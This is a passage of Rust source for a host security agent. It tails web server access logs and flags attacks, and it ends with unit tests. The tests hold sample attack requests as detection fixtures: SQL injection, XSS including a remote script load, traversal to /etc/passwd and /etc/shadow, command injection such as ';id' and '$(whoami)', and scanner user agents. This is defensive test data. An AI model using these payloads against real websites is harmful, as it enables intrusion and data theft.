                if pred(&n) && e.file_type().map(|t| t.is_file()).unwrap_or(false) {
                    out.push(format!("{dir}/{n}"));
                }
            }
        }
    };
    let access = |n: &str| n.contains("access") && (n.ends_with(".log") || n.ends_with("access_log") || n.ends_with("_log"));
    add_dir("/var/log/nginx", &access);
    add_dir("/var/log/apache2", &access);
    add_dir("/var/log/httpd", &access);
    // Plesk: /var/www/vhosts/system/<domain>/logs/access_log, access_ssl_log
    if let Ok(rd) = std::fs::read_dir("/var/www/vhosts/system") {
        for d in rd.flatten() {
            let dir = format!("/var/www/vhosts/system/{}/logs", d.file_name().to_string_lossy());
            add_dir(&dir, &|n: &str| n == "access_log" || n == "access_ssl_log" || n == "proxy_access_log" || n == "proxy_access_ssl_log");
        }
    }
    // ISPConfig: /var/log/ispconfig/httpd/<domain>/access.log
    if let Ok(rd) = std::fs::read_dir("/var/log/ispconfig/httpd") {
        for d in rd.flatten() {
            add_dir(&format!("/var/log/ispconfig/httpd/{}", d.file_name().to_string_lossy()), &|n: &str| n == "access.log");
        }
    }
    out.sort();
    out.dedup();
    out.truncate(200);
    out
}

/// At most this many access logs are read (manual, standard locations and running web servers together)
pub const MAX_LOGS: usize = 200;

/// Keep a log file once (the same file under two paths – symlinked panel folders, the path a server holds open – is
/// read only once); returns the path kept for this file
fn keep(p: &str, out: &mut Vec<String>, ids: &mut HashMap<(u64, u64), String>) -> Option<String> {
    use std::os::unix::fs::MetadataExt;
    let m = std::fs::metadata(p).ok().filter(|m| m.is_file())?;
    let id = (m.dev(), m.ino());
    if let Some(k) = ids.get(&id) {
        return Some(k.clone());
    }
    if out.len() >= MAX_LOGS {
        return None;
    }
    ids.insert(id, p.to_string());
    out.push(p.to_string());
    Some(p.to_string())
}

/// All access logs to read (0.9.14): logs added by the admin (`tyrosecd weblog add`) first, then the standard
/// locations, then the access logs of running web servers (open files and configuration, `servers::scan`). Only
/// existing regular files, each file once, at most `MAX_LOGS`. Returns the logs and the servers with their logs
/// renamed to the path kept.
pub fn discover_all(manual: &[String], found: &servers::Found) -> (Vec<String>, Vec<servers::Server>) {
    discover_from(manual, &discover(), found)
}

fn discover_from(manual: &[String], standard: &[String], found: &servers::Found) -> (Vec<String>, Vec<servers::Server>) {
    let (mut out, mut ids) = (Vec::new(), HashMap::new());
    for p in manual.iter().chain(standard.iter()) {
        keep(p, &mut out, &mut ids);
    }
    let mut srv = found.servers.clone();
    for s in srv.iter_mut() {
        let mut logs: Vec<String> = s.logs.iter().filter_map(|l| keep(l, &mut out, &mut ids)).collect();
        logs.dedup();
        s.logs = logs;
    }
    (out, srv)
}

/// What the agent reads (inventory `web`, 0.9.14): web servers seen, number of access logs read, manually added logs
#[derive(Clone, Debug, Default, PartialEq)]
pub struct WebStatus {
    pub servers: Vec<ServerStatus>,
    /// access logs read (all sources)
    pub logs: usize,
    /// logs added with `tyrosecd weblog add` (also those that do not exist yet)
    pub manual: usize,
}

#[derive(Clone, Debug, Default, PartialEq)]
pub struct ServerStatus {
    pub name: String,
    pub exe: String,
    /// access logs of this server that are read
    pub logs: usize,
    /// the server hands (some) access logs to a program or syslog
    pub piped: bool,
}

static STATUS: Mutex<Option<WebStatus>> = Mutex::new(None);

fn status_of(srv: &[servers::Server], read: impl Fn(&str) -> bool, logs: usize, manual: usize) -> WebStatus {
    WebStatus {
        servers: srv.iter().map(|s| ServerStatus { name: s.name.clone(), exe: s.exe.clone(), logs: s.logs.iter().filter(|l| read(l)).count(), piped: s.piped }).collect(),
        logs,
        manual,
    }
}

/// Current state for the inventory: from the running log analysis, otherwise (`tyrosecd inventory` without the agent)
/// what a discovery finds now
pub fn web_status() -> WebStatus {
    if let Some(s) = STATUS.lock().unwrap_or_else(|e| e.into_inner()).clone() {
        return s;
    }
    let (logs, srv) = discover_all(&[], &servers::cached());
    let ok: Vec<&String> = logs.iter().filter(|p| open_log(p).is_some()).collect();
    status_of(&srv, |l| ok.iter().any(|p| *p == l), ok.len(), 0)
}

/// Check a log path given by the admin (`tyrosecd weblog add`): absolute, an existing regular file that opens under
/// the same rules as every log (no FIFO/device, no symlink in a folder others can write). Returns how many of its
/// last lines are in a format the agent reads (combined/common) and how many lines were looked at.
pub fn probe_log(path: &str) -> Result<(usize, usize), String> {
    if !path.starts_with('/') || path.chars().any(|c| c.is_control()) {
        return Err("give the absolute path of the access log file".into());
    }
    if ["/proc/", "/sys/", "/dev/"].iter().any(|p| path.starts_with(p)) {
        return Err("not a log file".into());
    }
    let mut f = open_log(path).ok_or("not an existing regular file that can be opened safely (FIFOs, devices and symlinks in folders writable by others are refused)")?;
    let len = f.metadata().map(|m| m.len()).unwrap_or(0);
    f.seek(SeekFrom::Start(len.saturating_sub(64 * 1024))).map_err(|e| e.to_string())?;
    let mut buf = Vec::new();
    f.take(64 * 1024).read_to_end(&mut buf).map_err(|e| e.to_string())?;
    let text = String::from_utf8_lossy(&buf);
    // the last 20 complete lines (the first one read may be cut off)
    let last: Vec<&str> = text.lines().filter(|l| !l.trim().is_empty()).rev().take(20).collect();
    Ok((last.iter().filter(|l| parse_line(l).is_some()).count(), last.len()))
}

/// A monitored log file (follows log rotation via inode change and truncation).
struct Tail {
    path: String,
    file: std::fs::File,
    ino: u64,
    pending: Vec<u8>,
    /// the path did not exist on the last read without new data – look for logs again
    gone: bool,
}

/// Open a log file safely: regular files only (no FIFOs/devices – a FIFO would make the analysis hang), non-
/// blocking; if the file is in a directory writable by others than root (e.g. per-website logs or a
/// log directory owned by the web server user), a symlink as the last path component is not followed – otherwise
/// that user could replace `access.log` with a link to a root file. Symlinks created by the admin in
/// root-owned directories remain allowed.
fn open_log(path: &str) -> Option<std::fs::File> {
    use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
    let dir = std::path::Path::new(path).parent()?;
    let dm = std::fs::metadata(dir).ok()?;
    let untrusted = dm.uid() != 0 || dm.mode() & 0o022 != 0;
    let mut flags = libc::O_NONBLOCK;
    if untrusted {
        flags |= libc::O_NOFOLLOW;
    }
    let file = std::fs::OpenOptions::new().read(true).custom_flags(flags).open(path).ok()?;
    file.metadata().ok().filter(|m| m.is_file())?;
    Some(file)
}

impl Tail {
    fn open(path: &str) -> Option<Tail> {
        use std::os::unix::fs::MetadataExt;
        let mut file = open_log(path)?;
        file.seek(SeekFrom::End(0)).ok()?;
        let ino = file.metadata().ok()?.ino();
        Some(Tail { path: path.to_string(), file, ino, pending: Vec::new(), gone: false })
    }

    /// New complete lines (at most 4 MB per call, so that one file does not block everything)
    fn lines(&mut self) -> Vec<String> {
        use std::os::unix::fs::MetadataExt;
        let mut buf = vec![0u8; 64 * 1024];
        let mut total = 0;
        while total < 4 << 20 {
            match self.file.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    self.pending.extend_from_slice(&buf[..n]);
                    total += n;
                }
            }
        }
        if total == 0 {
            match std::fs::metadata(&self.path) {
                Ok(m) => {
                    self.gone = false;
                    if m.ino() != self.ino || m.len() < self.file.stream_position().unwrap_or(0) {
                        if let Some(nf) = open_log(&self.path) {
                            self.file = nf; // rotated: new file from the start
                            self.ino = m.ino();
                            self.pending.clear();
                        }
                    }
                }
                Err(_) => self.gone = true,
            }
        }
        let mut out = Vec::new();
        while let Some(i) = self.pending.iter().position(|&b| b == b'\n') {
            let line: Vec<u8> = self.pending.drain(..=i).collect();
            if line.len() <= 16 * 1024 {
                out.push(String::from_utf8_lossy(&line).trim_end().to_string());
            }
        }
        if self.pending.len() > 64 * 1024 {
            self.pending.clear(); // discard an overlong line without a line break
        }
        out
    }
}

/// Look for logs again at the latest after this time (new websites, servers started or moved)
const REDISCOVER: Duration = Duration::from_secs(300);
/// … and earlier (at most this often) when a log disappeared or the manually added logs changed
const REDISCOVER_MIN: Duration = Duration::from_secs(30);

/// Analyze logs until `stop`; `manual` returns the logs added by the admin (agent configuration, asked again every
/// 30 s); `emit` receives findings and login events.
pub fn run(stop: Arc<AtomicBool>, recent: Arc<RecentPhp>, manual: impl Fn() -> Vec<String>, emit: impl Fn(Out)) {
    let mut az = Analyzer::new(recent);
    let mut tails: HashMap<String, Tail> = HashMap::new();
    let mut last_discover = Instant::now() - Duration::from_secs(3600);
    let mut last_check = Instant::now();
    let mut extra = manual();
    // 0.9.21: traffic statistics (None = off or no log to read) and what is known per log
    let mut col: Option<stats::Collector> = None;
    let mut vmap: HashMap<String, String> = HashMap::new();
    let mut tstat: HashMap<String, TailStat> = HashMap::new();
    let mut known_names: Vec<String> = Vec::new();
    let mut known_dirty = false;
    let mut last_formats = Instant::now() - Duration::from_secs(3600);
    while !stop.load(Ordering::Relaxed) {
        let mut due = last_discover.elapsed() >= REDISCOVER;
        if last_check.elapsed() >= REDISCOVER_MIN {
            last_check = Instant::now();
            let m = manual();
            if m != extra {
                extra = m;
                due = true;
            }
            due |= last_discover.elapsed() >= REDISCOVER_MIN && tails.values().any(|t| t.gone);
        }
        if due {
            az.set_sites(docroots());
            let fnd = servers::cached();
            let (found, srv) = discover_all(&extra, &fnd);
            tails.retain(|p, _| found.contains(p));
            for p in &found {
                if !tails.contains_key(p) {
                    if let Some(t) = Tail::open(p) {
                        tails.insert(p.clone(), t);
                    }
                }
            }
            vmap = vhost_map(tails.keys(), &fnd.log_vhosts);
            known_names = known_vhosts(&vmap, &fnd.log_vhosts);
            known_dirty = true;
            tstat.retain(|p, _| tails.contains_key(p));
            let st = status_of(&srv, |l| tails.contains_key(l), tails.len(), extra.len());
            *STATUS.lock().unwrap_or_else(|e| e.into_inner()) = Some(st);
            last_discover = Instant::now();
        }
        let on = stats::enabled() && !tails.is_empty();
        if on && col.is_none() {
            col = Some(stats::Collector::new(now_s()));
            known_dirty = true;
        } else if !on && col.is_some() {
            col = None;
        }
        if known_dirty {
            if let Some(c) = col.as_mut() {
                c.set_known(known_names.iter().cloned());
                known_dirty = false;
            }
        }
        let mut busy = false;
        for (path, t) in tails.iter_mut() {
            let log = path.rsplit('/').take(2).collect::<Vec<_>>().into_iter().rev().collect::<Vec<_>>().join("/");
            let now = now_s();
            let log_vhost = vmap.get(path).map(|s| s.as_str());
            let (mut seen_n, mut parsed_n, mut fmts) = (0u64, 0u64, [0u64; 4]);
            for line in t.lines() {
                busy = true;
                seen_n += 1;
                // 0.9.12: a line is untrusted input – a panic while parsing or analysing it skips only this line
                let out = tyrosd_core::guard::isolated("access-log line", || {
                    // combined/common (regex) or one JSON object per line (Caddy, Traefik, nginx `escape=json`; 0.9.21)
                    let jl;
                    let (mut r, referer, fmt) = match parse_line_x(&line) {
                        Some((r, rf)) => (r, rf, "combined"),
                        None => match line.starts_with('{').then(|| json::parse(&line)).flatten() {
                            Some(j) => {
                                jl = j.referer;
                                (j.req, jl.as_deref(), j.fmt)
                            }
                            None => {
                                if let Some(c) = col.as_mut() {
                                    c.unparsed(now);
                                }
                                return None;
                            }
                        },
                    };
                    parsed_n += 1;
                    fmts[stats::fmt_index(fmt)] += 1;
                    // blocking plan S0: the trusted client address (TCP peer unless a configured proxy forwards one)
                    let (ip, _trust) = clientip::apply(&line, &r.ip);
                    r.ip = ip;
                    // share of the requests per address (proxy protection before IP blocks)
                    let attack = attack_pattern(&r);
                    share::note(&r, r.status >= 400 || attack.is_some());
                    if let Some(c) = col.as_mut() {
                        // website: the host in the log line, else the one website of this log file (configuration, file name), else none
                        let own;
                        let vh: &str = match stats::clean_vhost(&r.vhost) {
                            Some(v) => {
                                own = v;
                                &own
                            }
                            None => log_vhost.unwrap_or(stats::NONE),
                        };
                        c.note(now, &stats::Rec { req: &r, vhost: vh, referer, attack, fmt });
                    }
                    let mut outs = az.feed_checked(&r, &log, attack);
                    // 0.9.20 trial: rule-set patterns (off by default, additive, reported only to the trial phase)
                    // A request the older rules already flag is not counted a second time. MERGE (block-agent): `clientip::apply`
                    // replaces `r.ip` before this point; this call must stay AFTER it (or call `oss::scan_for(&r, &ip, ..)` with the
                    // trusted address): the hourly key is `ip|group`.
                    // Review M2: `legacy_flagged` (three lower-casing path scans) only matters to the trial; with the trial off (default)
                    // `oss::scan` returns at once and the result would be thrown away.
                    if oss::enabled() {
                        let legacy = attack.or_else(|| legacy_flagged(&r, &outs));
                        oss::scan(&r, &log, legacy, &mut outs);
                    }
                    Some(outs)
                });
                for o in out.flatten().into_iter().flatten() {
                    emit(o);
                }
            }
            if seen_n > 0 {
                let e = match tstat.get_mut(path) {
                    Some(e) => e,
                    None => tstat.entry(path.clone()).or_insert_with(|| TailStat { since: Some(Instant::now()), ..Default::default() }),
                };
                e.seen += seen_n;
                e.parsed += parsed_n;
                for i in 0..4 {
                    e.fmts[i] += fmts[i];
                }
            }
        }
        if let Some(c) = col.as_mut() {
            for w in c.drain(now_s()) {
                emit(Out::Stats(w));
            }
        }
        if last_formats.elapsed() >= Duration::from_secs(60) {
            last_formats = Instant::now();
            publish_formats(&mut tstat, &tails);
        }
        for o in az.flush(false) {
            emit(o);
        }
        if !busy {
            std::thread::sleep(Duration::from_millis(1000));
        }
    }
    for o in az.flush(true) {
        emit(o);
    }
}

/// Counters per log for `web.formats` (inventory): lines read, lines understood, format
#[derive(Default)]
struct TailStat {
    seen: u64,
    parsed: u64,
    /// parsed lines per format: combined, nginx_json, caddy_json, traefik_json
    fmts: [u64; 4],
    since: Option<Instant>,
}

/// publish `web.formats` (at most 8, busiest first) and let old counts fade (halved every hour, so a fixed format stops warning)
fn publish_formats(tstat: &mut HashMap<String, TailStat>, tails: &HashMap<String, Tail>) {
    let mut v = Vec::new();
    for (p, e) in tstat.iter_mut() {
        if !tails.contains_key(p) {
            continue;
        }
        if e.since.is_some_and(|s| s.elapsed() >= Duration::from_secs(3600)) {
            e.seen /= 2;
            e.parsed /= 2;
            for f in e.fmts.iter_mut() {
                *f /= 2;
            }
            e.since = Some(Instant::now());
        }
        let best = (0..4).max_by_key(|i| e.fmts[*i]).filter(|i| e.fmts[*i] > 0);
        let n = (0..4).filter(|i| e.fmts[*i] > 0).count();
        let fmt = match (best, n) {
            (None, _) => "unknown",
            (_, n) if n > 1 => "mixed",
            (Some(0), _) => "combined",
            (Some(1), _) => "nginx_json",
            (Some(2), _) => "caddy_json",
            _ => "traefik_json",
        };
        v.push(stats::LogFormat { src: stats::path_hash(p), fmt: fmt.into(), seen: e.seen, parsed: e.parsed });
    }
    stats::set_formats(v);
}

/// log file (as the tail knows it) → the one website it belongs to: the configuration (`server { access_log }`, `<VirtualHost>
/// CustomLog`; the same file under another path is found by device and inode), else the log file name (`example.com.access.log`,
/// Plesk and ISPConfig folders)
/// The website names this host knows: server names of the web server configuration (and the panel directories), names of the log files.
/// A `www.` name and the bare name count as one. Wildcards (`*.example.org`, `_`) name no website.
fn known_vhosts(vmap: &HashMap<String, String>, conf: &HashMap<String, String>) -> Vec<String> {
    let mut set: std::collections::BTreeSet<String> = std::collections::BTreeSet::new();
    let mut add = |n: &str| {
        let n = n.trim();
        if n.is_empty() || n.contains('*') || n == "_" {
            return;
        }
        if let Some(c) = stats::clean_vhost(n) {
            let c = c.into_owned();
            if let Some(b) = c.strip_prefix("www.") {
                set.insert(b.to_string());
            } else {
                set.insert(format!("www.{c}"));
            }
            set.insert(c);
        }
    };
    for v in vmap.values().chain(conf.values()) {
        add(v);
    }
    for (_, names) in docroots() {
        for n in names.split(',') {
            add(n);
        }
    }
    set.into_iter().take(2048).collect()
}

fn vhost_map<'a>(paths: impl Iterator<Item = &'a String>, conf: &HashMap<String, String>) -> HashMap<String, String> {
    use std::os::unix::fs::MetadataExt;
    let ids: HashMap<(u64, u64), &String> =
        conf.iter().filter(|(_, v)| !v.is_empty()).filter_map(|(l, v)| std::fs::metadata(l).ok().map(|m| ((m.dev(), m.ino()), v))).collect();
    let mut out = HashMap::new();
    for p in paths.take(MAX_LOGS) {
        let from_conf =
            conf.get(p).filter(|v| !v.is_empty()).cloned().or_else(|| std::fs::metadata(p).ok().and_then(|m| ids.get(&(m.dev(), m.ino())).map(|v| (*v).clone())));
        // a log named in the configuration for several websites (empty entry) stays without a website
        let shared = conf.get(p).is_some_and(|v| v.is_empty());
        if let Some(v) = from_conf.or_else(|| if shared { None } else { stats::vhost_from_path(p) }) {
            out.insert(p.clone(), v);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    #[test]
    fn same_webroot_keeps_all_vhost_names() {
        let v = vec![
            ("/var/www/wp".to_string(), "wp.lab".to_string()),
            ("/var/www/wp".to_string(), "wpa.lab".to_string()),
            ("/var/www/x".to_string(), String::new()),
            ("/var/www/wp".to_string(), "WP.lab, www.wp.lab".to_string()),
        ];
        let m = merge_same_roots(v);
        assert_eq!(m.len(), 2);
        let wp = m.iter().find(|(r, _)| r == "/var/www/wp").unwrap();
        let names: Vec<&str> = wp.1.split(", ").collect();
        assert_eq!(names.len(), 3, "{names:?}");
        for n in ["wp.lab", "wpa.lab", "www.wp.lab"] {
            assert!(names.contains(&n), "{n}");
        }
    }


    #[test]
    fn older_rules_silence_the_trial_patterns() {
        // review 2026-12-19 M4: sensitive file, scanner path, login attempt and a detection of the same request are older rules' business
        let r = |m: &str, path: &str, st: u16, ua: &str| Req { vhost: String::new(), ip: "203.0.113.9".into(), method: m.into(), path: path.into(), query: String::new(), status: st, size: 10, ua: ua.into(), ts_ms: 0 };
        assert_eq!(legacy_flagged(&r("GET", "/.env", 200, "x"), &[]), Some("sensitive"));
        assert_eq!(legacy_flagged(&r("GET", "/phpmyadmin/index.php", 404, "x"), &[]), Some("scanner_path"));
        assert_eq!(legacy_flagged(&r("POST", "/wp-login.php", 200, "x"), &[]), Some("login"));
        let det = Out::Detect(Detection { rule: "x".into(), ..Default::default() });
        assert_eq!(legacy_flagged(&r("GET", "/index.php", 200, "x"), &[det]), Some("detection"));
        assert_eq!(legacy_flagged(&r("GET", "/index.php", 200, "Mozilla/5.0"), &[]), None);
        assert_eq!(legacy_flagged(&r("GET", "/shop/", 200, "Mozilla/5.0"), &[]), None);
        // a request of a scanner user agent (pattern 913100 of the pack) on a path the older rules call sensitive: the older rules
        // report it, so `oss::scan` is called with their verdict and stays silent (see the oss tests for the `attack` argument)
        assert_eq!(legacy_flagged(&r("GET", "/.env", 404, "sqlmap/1.8"), &[]), Some("sensitive"));
    }

    #[test]
    fn decoy_secret_url_and_file_fetch() {
        set_decoys(vec![DecoyWeb { id: 7, url_path: "/admin-backup-7f3a9c/".into(), file_name: ".env.backup".into() }]);
        let mut az = Analyzer::new(std::sync::Arc::new(RecentPhp::default()));
        let req = |path: &str| Req { vhost: "shop.example".into(), ip: "203.0.113.9".into(), method: "GET".into(), path: path.into(), query: String::new(), status: 404, size: 10, ua: String::new(), ts_ms: 0 };
        let out = az.feed(&req("/admin-backup-7f3a9c/login"), "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.rule == "decoy_url" && d.severity == "critical" && d.key == "decoy:7"));
        let out = az.feed(&req("/.env.backup"), "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.rule == "decoy_fetched"));
        // similar but different path: no hit
        assert!(decoy_hit("/admin-backup-7f3a9").is_none());
        set_decoys(Vec::new());
    }

    use super::*;

    const COMBINED: &str = r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /wp-content/uploads/2026/11/x.php?cmd=id HTTP/1.1" 200 512 "-" "curl/8.0""#;

    #[test]
    fn parses_formats() {
        let r = parse_line(COMBINED).unwrap();
        assert_eq!((r.ip.as_str(), r.method.as_str(), r.path.as_str(), r.query.as_str(), r.status, r.size), ("203.0.113.9", "GET", "/wp-content/uploads/2026/11/x.php", "cmd=id", 200, 512));
        assert_eq!(r.ua, "curl/8.0");
        let v = parse_line(r#"shop.example:443 2001:db8::7 - - [15/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/2.0" 302 0 "https://shop.example/wp-login.php" "Mozilla""#).unwrap();
        assert_eq!((v.vhost.as_str(), v.ip.as_str(), v.status), ("shop.example", "2001:db8::7", 302));
        let c = parse_line(r#"198.51.100.1 - - [15/Nov/2026:10:00:00 +0100] "GET /a%20b.php HTTP/1.0" 404 -"#).unwrap();
        assert_eq!((c.path.as_str(), c.size), ("/a b.php", 0));
        assert!(parse_line("broken").is_none());
        assert!(parse_line(r#"198.51.100.4 - - [x] "\x16\x03\x01" 400 0 "-" "-""#).is_none()); // TLS on an HTTP port
    }

    #[test]
    fn probes_become_statistics_not_alerts() {
        let root = std::env::temp_dir().join(format!("wp-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.set_sites(vec![(root.to_string_lossy().into_owned(), String::new())]);
        for p in ["/.env", "/phpmyadmin/index.php", "/does-not-exist.php", "/.git/config"] {
            let st = if p == "/.env" { 200 } else { 404 };
            let r = parse_line(&format!(r#"91.92.93.20 - - [15/Nov/2026:10:00:00 +0100] "GET {p} HTTP/1.1" {st} 900 "-" "x""#)).unwrap();
            assert!(a.feed(&r, "l").is_empty(), "{p}");
        }
        let ok = parse_line(r#"91.92.93.20 - - [15/Nov/2026:10:00:00 +0100] "GET /index.php HTTP/1.1" 200 900 "-" "x""#).unwrap();
        assert!(a.feed(&ok, "l").is_empty());
        let out = a.flush(true);
        let Some(Out::Detect(d)) = out.first() else { panic!("no statistics") };
        assert_eq!((d.rule.as_str(), d.severity.as_str()), ("web_probes", "info"));
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!((v["total"].as_u64(), v["ips"][0]["ip"].as_str(), v["ips"][0]["n"].as_u64()), (Some(4), Some("91.92.93.20"), Some(4)));
        assert!(a.flush(true).is_empty()); // reset
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn statistics_say_how_the_address_was_determined() {
        let _g = clientip::TEST_GUARD.lock().unwrap_or_else(|e| e.into_inner());
        clientip::set_trusted(&["172.18.0.0/16".to_string()]);
        clientip::reset_notes();
        let root = std::env::temp_dir().join(format!("wp-trust-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.set_sites(vec![(root.to_string_lossy().into_owned(), String::new())]);
        let lines = [
            // trusted proxy forwards a client: resolved
            r#"172.18.0.1 - - [15/Nov/2026:10:00:00 +0100] "GET /.env HTTP/1.1" 404 9 "-" "x" "198.51.100.77""#,
            // private peer that is not trusted: unknown proxy, the forwarded value is ignored
            r#"10.9.9.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.env HTTP/1.1" 404 9 "-" "x" "198.51.100.78""#,
            // public peer with a forged forwarded field: the peer stays the client
            r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.env HTTP/1.1" 404 9 "-" "x" "8.8.8.8""#,
        ];
        for l in lines {
            let mut r = parse_line(l).unwrap();
            r.ip = clientip::apply(l, &r.ip).0;
            a.feed(&r, "l");
        }
        let out = a.flush(true);
        let Some(Out::Detect(d)) = out.first() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let by = |ip: &str| v["ips"].as_array().unwrap().iter().find(|i| i["ip"] == ip).cloned().unwrap_or_default();
        assert_eq!(by("198.51.100.77")["trust"], "resolved");
        assert_eq!(by("10.9.9.9")["trust"], "unknown_proxy");
        assert!(by("198.51.100.78").is_null(), "an untrusted forwarded value is never used");
        assert!(by("203.0.113.9")["trust"].is_null() && by("8.8.8.8").is_null());
        assert!(clientip::noted("198.51.100.77").is_none(), "notes are reset with the statistics");
        clientip::set_trusted(&[]);
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn attack_patterns_in_request_line_and_user_agent() {
        let req = |target: &str, ua: &str| parse_line(&format!(r#"203.0.113.5 - - [05/Dec/2026:10:00:00 +0100] "GET {target} HTTP/1.1" 404 10 "-" "{ua}""#)).unwrap();
        for (t, k) in [
            ("/?id=1%20UNION%20ALL%20SELECT%20NULL,version()--", "sqli"),
            ("/?q=1'%20or%20'1'='1", "sqli"),
            ("/item?id=1%20AND%20SLEEP(5)", "sqli"),
            ("/?s=x%20from%20information_schema.tables", "sqli"),
            ("/?q=%3Cscript%3Ealert(1)%3C/script%3E", "xss"),
            ("/?q=%253Cscript%253Ealert(1)", "xss"),
            ("/?x=%3Cimg%20src=x%20onerror=prompt(1)%3E", "xss"),
            ("/?u=javascript:prompt(1)", "xss"),
            ("/index.php?file=../../../../etc/passwd", "traversal"),
            ("/?f=..%2f..%2fetc%2fshadow", "traversal"),
            ("/?page=php://filter/convert.base64-encode/resource=index", "traversal"),
            ("/?cmd=;cat%20/etc/hosts", "traversal"),
            ("/?host=127.0.0.1;id", "command"),
            ("/?x=$(whoami)", "command"),
            ("/cgi-bin/x?a=/bin/bash%20-c", "command"),
            ("/?c=system('id')", "code"),
            ("/?x=%3C?php%20phpinfo();", "code"),
        ] {
            assert_eq!(attack_pattern(&req(t, "Mozilla/5.0")), Some(k), "{t}");
        }
        assert_eq!(attack_pattern(&req("/", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)")), Some("tool"));
        assert_eq!(attack_pattern(&req("/", "sqlmap/1.8#stable (https://sqlmap.org)")), Some("tool"));
        // ordinary requests of websites and shops
        for t in [
            "/", "/wp-login.php", "/?s=union+station+select+menu", "/blog/how-to-select-a-union", "/?p=123&preview=true",
            "/shop/category?order=price&dir=asc", "/wp-json/wp/v2/posts?_embed", "/?utm_source=newsletter&utm_campaign=x",
            "/search?q=system+requirements", "/?q=evaluation+report", "/catalog/cats-and-dogs", "/en/identity/", "/assets/app.js?v=1.2.3",
            "/?redirect_to=https%3A%2F%2Fexample.com%2Fwp-admin%2F", "/?q=rock+%26+roll", "/?q=O'Reilly+books",
            // live logs 05.12.2026: shortened links of crawlers, broken data URI
            "/en/usa/boston/restaurants/x/www.yellowpages.com/hyde-park.../little-haiti", "/de/x/www.rent.com/.../denham-springs",
            "/data:image/svg+xml,%3Csvg%20xmlns='http://www.w3.org/2000/svg'%20viewBox='0%200%2064%2064'%3E",
        ] {
            assert_eq!(attack_pattern(&req(t, "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")), None, "{t}");
        }
    }

    /// CRS v4.31.0 tests recognised by 0.9.12 in the purple run of 07.12.2026 (access log of the test server)
    const CRS_DETECTED: &[(&str, &str, &str)] = &[
        ("crs-913100-1", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:51:24 +0000] "GET /get HTTP/1.1" 404 451 "-" "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 5.1; SV1; .NET CLR 2.0.50727) Havij""##),
        ("crs-913100-2", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:52:25 +0000] "GET /get HTTP/1.1" 404 451 "-" "Arachni/0.2.1""##),
        ("crs-913100-4", "tool", r##"203.0.113.50 - - [07/Dec/2026:08:53:33 +0000] "GET /get HTTP/1.1" 404 451 "-" "nessus""##),
        ("crs-930110-2", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:55:57 +0000] "GET /get?arg=../../../etc/passwd HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-930120-1", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:57:04 +0000] "GET /get/index.php?file=News&op=../../../../../boot.ini%00 HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-932160-1", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:58:31 +0000] "GET /get?932160-1=cat%20/etc/passwd HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941100-1", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:00:29 +0000] "GET /get/demo/xss/xml/vuln.xml.php?input=<script+xmlns=\"http://www.w3.org/1999/xhtml\">setTimeout(\"top.frame2.location=\"javascript:(function+()+{var+x+=+document.createElement(\\\\\"script\\\\\");x.src+=+\\\\\"//sdl.me/popup.js?//\\\\\";document.childNodes\\\\[0\\\\].appendChild(x);}());\"\",1000)</script>&// HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941100-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:01:36 +0000] "GET /get/char_test?mime=text/xml&body=%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%20src=%22data:,alert(1)%22%20/%3E HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941110-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:03:10 +0000] "GET /get?x=<script+>alert(1);</script> HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941160-1", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:04:18 +0000] "GET /get/demo/xss/xml/vuln.xml.php?input=<script+xmlns=\"http://www.w3.org/1999/xhtml\">setTimeout(\"top.frame2.location=\"javascript:(function+()+{var+x+=+document.createElement(\\\\\"script\\\\\");x.src+=+\\\\\"//sdl.me/popup.js?//\\\\\";document.childNodes\\\\[0\\\\].appendChild(x);}());\"\",1000)</script>&// HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
        ("crs-941160-2", "xss", r##"203.0.113.50 - - [07/Dec/2026:09:05:26 +0000] "GET /get/char_test?mime=text/xml&body=%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%20src=%22data:,alert(1)%22%20/%3E HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
    ];
    /// CRS tests with the payload visible in the query that 0.9.12 missed (0.9.13: O-1, O-2, O-3)
    const CRS_NEW: &[(&str, &str, &str)] = &[
        ("crs-930100-2", "traversal", r##"203.0.113.50 - - [07/Dec/2026:08:55:06 +0000] "GET /get?foo=.../.../WINDOWS/win.ini HTTP/1.1" 404 451 "-" "OWASP CRS test agent""##),
